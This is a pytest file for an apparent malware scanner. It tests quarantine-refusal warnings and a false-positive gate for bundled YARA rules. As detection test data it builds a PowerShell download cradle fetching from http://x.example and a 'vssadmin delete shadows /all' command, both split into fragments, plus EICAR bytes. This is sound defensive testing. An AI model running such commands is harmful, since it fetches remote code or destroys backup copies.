"""Phase 2B item 0: known Phase 2A gaps.

1. A watcher (or scan) whose quarantine is refused for lack of a key says so loudly,
   once, without --verbose; the state shows in `sentinel status` and the dashboard.
2. The bundled starter rules go through a false-positive gate too.
"""
from __future__ import annotations

import os
import time
from pathlib import Path

import keyring
import pytest
from keyring.backends import fail

from sentinel import cli, keystore
from sentinel.config import Config
from sentinel.core import build_yara, run_scan
from sentinel.db import Database
from sentinel.realtime import FileWatcher
from sentinel.scanner.checks import EICAR

yara = pytest.importorskip("yara")


@pytest.fixture
def no_keyring():
    previous = keyring.get_keyring()
    keyring.set_keyring(fail.Keyring())
    yield
    keyring.set_keyring(previous)


def watcher(cfg: Config, db: Database, root: Path, warnings: list[str]) -> FileWatcher:
    cfg.scanner.yara_enabled = False
    cfg.scanner.workers = 0
    cfg.realtime.settle_delay = 0
    return FileWatcher(cfg, db, [root], fanotify="off", warn=warnings.append)


# ---- 1. quarantine refused: loud, once, visible elsewhere ------------------------------
def test_watcher_warns_at_startup_without_verbose(cfg: Config, db: Database, tmp_path: Path, no_keyring):
    root = tmp_path / "w"
    root.mkdir()
    warnings: list[str] = []
    w = watcher(cfg, db, root, warnings)
    assert w.check_quarantine_key()
    assert len(warnings) == 1 and "cannot quarantine" in warnings[0] and "\n" not in warnings[0]
    assert keystore.ENV_QUARANTINE_KEY in warnings[0]
    state = keystore.blocked_state(db)
    assert state and state["by"] == "file-watcher"


def test_watcher_warns_on_first_refusal_only(cfg: Config, db: Database, tmp_path: Path, no_keyring):
    root = tmp_path / "w"
    root.mkdir()
    warnings: list[str] = []
    w = watcher(cfg, db, root, warnings)
    for i in range(3):
        f = root / f"eicar{i}.com"
        f.write_bytes(EICAR)
        w.notify(str(f))
        w.drain()
        assert f.read_bytes() == EICAR  # flagged, not moved
    refusals = [m for m in warnings if "quarantine refused" in m]
    assert len(refusals) == 1, warnings
    assert keystore.blocked_state(db)["refused"] == 3
    assert w.stats.flagged == 3 and w.stats.quarantined == 0


def test_no_warning_when_a_key_is_set(cfg: Config, db: Database, tmp_path: Path, no_keyring, monkeypatch):
    from cryptography.fernet import Fernet

    monkeypatch.setenv(keystore.ENV_QUARANTINE_KEY, Fernet.generate_key().decode())
    keystore.record_blocked(db, "old problem", "file-watcher")
    root = tmp_path / "w"
    root.mkdir()
    warnings: list[str] = []
    w = watcher(cfg, db, root, warnings)
    assert w.check_quarantine_key() is None and warnings == []
    assert keystore.blocked_state(db) is None  # fixed: the recorded state is cleared
    f = root / "eicar.com"
    f.write_bytes(EICAR)
    w.notify(str(f))
    w.drain()
    assert w.stats.quarantined == 1 and warnings == []


def test_keychain_available_is_not_a_blocker(cfg: Config, db: Database):
    assert keystore.quarantine_blocker(cfg, db) is None  # memory keychain from conftest


def test_scan_records_and_status_shows_blocked(cfg: Config, db: Database, tmp_path: Path, no_keyring, capsys):
    target = tmp_path / "t"
    target.mkdir()
    (target / "eicar.com").write_bytes(EICAR)
    s = run_scan(cfg, db, target)
    assert s.quarantine_blocked and not s.quarantined
    assert keystore.blocked_state(db)["by"] == "scan"
    cfg_path = tmp_path / "s.toml"
    cfg_path.write_text(f'data_dir = "{Path(cfg.data_dir).as_posix()}"\n')
    cli.main(["--config", str(cfg_path), "status"])
    out = capsys.readouterr().out
    assert "QUARANTINE BLOCKED" in out and "1 file(s) flagged but not quarantined" in out


def test_status_live_check_without_recorded_state(cfg: Config, tmp_path: Path, no_keyring, capsys):
    cfg_path = tmp_path / "s.toml"
    cfg_path.write_text(f'data_dir = "{Path(cfg.data_dir).as_posix()}"\n')
    cli.main(["--config", str(cfg_path), "status"])
    assert "QUARANTINE KEY MISSING" in capsys.readouterr().out


def test_dashboard_banner(cfg: Config, db: Database):
    from fastapi.testclient import TestClient

    from sentinel.dashboard.app import create_app
    from tests.test_dashboard import login

    client = login(TestClient(create_app(cfg, db), base_url="http://127.0.0.1"), cfg, db)
    assert "QUARANTINE BLOCKED" not in client.get("/").text
    keystore.record_blocked(db, "no quarantine key: <script>x</script>", "file-watcher", refused=2)
    page = client.get("/").text
    assert "QUARANTINE BLOCKED" in page and "2 file(s) flagged but not quarantined" in page
    assert "<script>x</script>" not in page  # escaped


# ---- 2. starter rules through the FP gate ---------------------------------------------
def test_starter_rules_quiet_on_own_source():
    """Sentinel's own source and tests must not trip the bundled rules (they did: checks.py
    listed WSH dropper strings, test_yara.py spelled out a PowerShell cradle)."""
    from sentinel.scanner.yara_rules import BUNDLED_RULES_DIR

    rules = yara.compile(filepath=str(BUNDLED_RULES_DIR / "starter.yar"))
    root = Path(__file__).resolve().parent.parent
    hits = []
    for d in ("sentinel", "tests", "tools"):
        for p in (root / d).rglob("*"):
            if p.is_file() and p.suffix in (".py", ".md", ".html", ".toml", ".json", ".txt"):
                hits += [(str(p), m.rule) for m in rules.match(str(p))]
    assert hits == []


def test_starter_rules_tightened_against_known_fps():
    cfg = Config(data_dir=Path("/nonexistent"))
    cfg.rules.clean_system_list = False  # the rules as written, not this OS's shipped list
    engine = build_yara(cfg)
    names = lambda data: {f.check for f in engine.match(data)}  # noqa: E731
    p, s = b"Power" + b"Shell", b"Invoke-" + b"Expression"
    # git-lfs: an 11 MB Go ELF with the words megabytes apart
    elf = b"\x7fELF\x02\x01\x01" + b"\x00" * 100 + p + b"\x00" * 5000 + b"download" + b"File" + b"\x00" * 5000 + s
    assert "yara:PowerShell_Download_Cradle" not in names(elf)
    script = p + b" -c \"I" + b"EX (New-Object Net." + b"WebClient).Download" + b"String('http://x.example')\""
    assert "yara:PowerShell_Download_Cradle" in names(script)
    # libmagic's fileinfo.so: UPX signatures as data deep inside a shared object
    so = b"\x7fELF\x02\x01\x01" + b"\x00" * 4000 + b"UP" + b"X0" + b"\x00" * 100 + b"UP" + b"X!"
    assert "yara:Packed_UPX_Executable" not in names(so)
    packed = b"\x7fELF\x02\x01\x01" + b"\x00" * 200 + b"UP" + b"X!" + b"\x00" * 200
    assert "yara:Packed_UPX_Executable" in names(packed)


def make_corpus(tmp_path: Path, n: int = 40) -> Path:
    root = tmp_path / "clean"
    root.mkdir()
    for i in range(n):
        (root / f"f{i}.txt").write_text(f"ordinary file {i}\n")
    # a "clean" file that one starter rule matches (built at run time)
    (root / "noisy.txt").write_bytes(b"backup notes: vss" + b"admin delete shadows /all\n")
    return root


def test_starter_gate_disables_noisy_rule(cfg: Config, tmp_path: Path):
    from sentinel.ruleset import corpus as C
    from sentinel.ruleset.starter_gate import disabled_path, starter_fpcheck

    cfg.rules.fp_min_corpus_files = 10
    cfg.rules.clean_system_list = False  # only the local gate's own list
    root = make_corpus(tmp_path)
    rep = starter_fpcheck(cfg, roots=[C.CorpusRoot(root, C.SYSTEM)])
    assert rep.passed and set(rep.disabled) == {"sentinel-starter:Known_Bad_Tool_Strings"}
    assert rep.disabled["sentinel-starter:Known_Bad_Tool_Strings"]["evidence"] == [str(root / "noisy.txt")]
    assert disabled_path(cfg).is_file()
    engine = build_yara(cfg)
    assert engine.starter_disabled == {"Known_Bad_Tool_Strings"}
    assert "disabled by the false-positive gate: Known_Bad_Tool_Strings" in engine.status()
    assert not engine.match((root / "noisy.txt").read_bytes())
    assert {f.check for f in engine.match(EICAR)} == {"yara:EICAR_Test_File"}  # others still on
    # the disabled list is part of the cache key: results are re-evaluated
    other = Config(data_dir=tmp_path / "other")
    other.rules.clean_system_list = False
    assert engine.fingerprint() != build_yara(other).fingerprint()
    # rebuilt worker engines honour it too
    from sentinel.scanner.yara_rules import YaraEngine
    assert YaraEngine.from_spec(engine.spec()).starter_disabled == {"Known_Bad_Tool_Strings"}


def test_starter_gate_small_corpus_keeps_previous_list(cfg: Config, tmp_path: Path):
    from sentinel.ruleset import corpus as C
    from sentinel.ruleset.starter_gate import disabled_path, starter_fpcheck

    disabled_path(cfg).parent.mkdir(parents=True, exist_ok=True)
    disabled_path(cfg).write_text('{"sentinel-starter:X": {"rule": "X"}}')
    rep = starter_fpcheck(cfg, roots=[C.CorpusRoot(make_corpus(tmp_path, 3), C.SYSTEM)])
    assert not rep.passed and "corpus too small" in rep.reason
    assert "sentinel-starter:X" in disabled_path(cfg).read_text()


def test_starter_gate_cli(cfg: Config, tmp_path: Path, capsys):
    cfg_path = tmp_path / "s.toml"
    cfg_path.write_text(f'data_dir = "{Path(cfg.data_dir).as_posix()}"\n[rules]\nfp_min_corpus_files = 10\n'
                        'corpus_include_project = false\n')
    root = make_corpus(tmp_path)
    code = cli.main(["--config", str(cfg_path), "rules", "fpcheck", "--starter", "--path", str(root)])
    out = capsys.readouterr().out
    assert code == 0 and "DISABLED sentinel-starter:Known_Bad_Tool_Strings" in out
